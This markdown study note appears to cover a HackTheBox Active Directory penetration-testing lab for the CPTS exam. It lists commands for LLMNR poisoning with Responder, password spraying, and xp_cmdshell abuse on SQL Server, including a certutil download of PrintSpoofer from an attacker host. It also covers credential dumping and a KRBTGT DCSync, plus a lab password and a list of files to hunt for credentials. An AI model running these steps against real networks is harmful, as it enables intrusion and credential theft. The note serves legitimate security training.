```markdown
---
tags:
  - cpts
  - penetration-testing
  - ad-enumeration-attacks
date: "2023-10-17"
status: complete
difficulty: advanced
---

# AD Enumeration & Attacks - Skills Assessment Part II

> **🎯 Objective:** Demonstrate advanced Active Directory penetration testing using SUPERIOR pivoting methodology with SSH dynamic port forwarding and proxychains.

---

## 📋 Overview

**Skills Assessment Part II** covers LLMNR poisoning, credential hunting, SQL exploitation, privilege escalation, and domain compromise. The assessment uses a professional pivoting setup involving `ssh -D 9050` + `proxychains`.

**Key Concepts:**
- **LLMNR Poisoning**: Passive credential harvesting
- **Password Spraying**: Weak credential discovery
- **File Hunting**: Sensitive data discovery with Snaffler
- **SQL Server Exploitation**: Database server compromise
- **Privilege Escalation**: PrintSpoofer SeImpersonatePrivilege abuse
- **Credential Extraction**: Memory-based credential harvesting
- **ACL Abuse**: GenericAll rights exploitation
- **DCSync Attacks**: Domain replication abuse

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
ssh htb-student@TARGET_IP -D 9050
sudo nano /etc/proxychains4.conf
# Add: socks5 127.0.0.1 9050
```

### Service-Specific Enumeration
```bash
proxychains nmap -p 88,445,3389 --open 172.16.7.0/24
proxychains crackmapexec smb internal_network
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LLMNR Poisoning Success | Credentials exposed | High |
| Weak Passwords | Easy to crack | Medium |
| SQL Server Misconfigurations | Database access possible | High |
| SeImpersonatePrivilege Abuse | Domain compromise risk | Critical |

### Misconfiguration Checklist
- [ ] LLMNR/NBT-NS poisoning success
- [ ] Weak passwords in use
- [ ] SQL Server misconfigurations
- [ ] SeImpersonatePrivilege abuse

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: LLMNR Poisoning
```bash
sudo responder -I ens224 -wrfv
```

### Attack Vector 2: Password Spraying
```powershell
.\kerbrute_windows_amd64.exe passwordspray -d INLANEFREIGHT.LOCAL .\adusers.txt Welcome1
```

### Attack Vector 3: SQL Server Exploitation
```bash
proxychains mssqlclient.py netdb:'D@ta_bAse_adm1n!'@172.16.7.60
enable_xp_cmdshell
xp_cmdshell whoami /priv
xp_cmdshell certutil -urlcache -split -f "http://172.16.7.240:9000/PrintSpoofer64.exe" c:\windows\temp\PrintSpoofer64.exe
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
proxychains smbclient -U "administrator" \\\\172.16.7.60\\C$
cd Users\Administrator\Desktop\
get flag.txt
```

### Persistence & Lateral Movement
```bash
proxychains crackmapexec smb target_range -u user -p pass --lsa
proxychains impacket-secretsdump administrator:Welcome1@172.16.7.3 -just-dc-user KRBTGT
```

---

## 🗺️ Exam Mental Model

```text
AD Enumeration & Attacks -> LLMNR Poisoning -> Password Spraying -> SQL Exploitation -> Privilege Escalation -> Domain Compromise
```

> [!SUCCESS] AD Attack Rule of Thumb
> Use SSH dynamic port forwarding + proxychains for seamless pivoting.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LLMNR Poisoning | Network monitoring for unusual SMB traffic | Disable LLMNR/NBT-NS |
| SQL Server Misconfigurations | Regular audits and hardening | Least privilege access |
| SeImpersonatePrivilege Abuse | Monitor for unauthorized privilege changes | Restrict SeImpersonatePrivilege |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `ssh -D` + `proxychains` for pivoting.
> 2. LLMNR poisoning is a reliable method to obtain credentials.
> 3. SQL Server misconfigurations can be exploited for privilege escalation.

---

## 🔗 Related Topics

- [[AD Enumeration]]
- [[SQL Exploitation]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Advanced Assessment
- [ ] CTF Challenge: AD PrivEsc
- [ ] Reproduce exploit manually without tools
```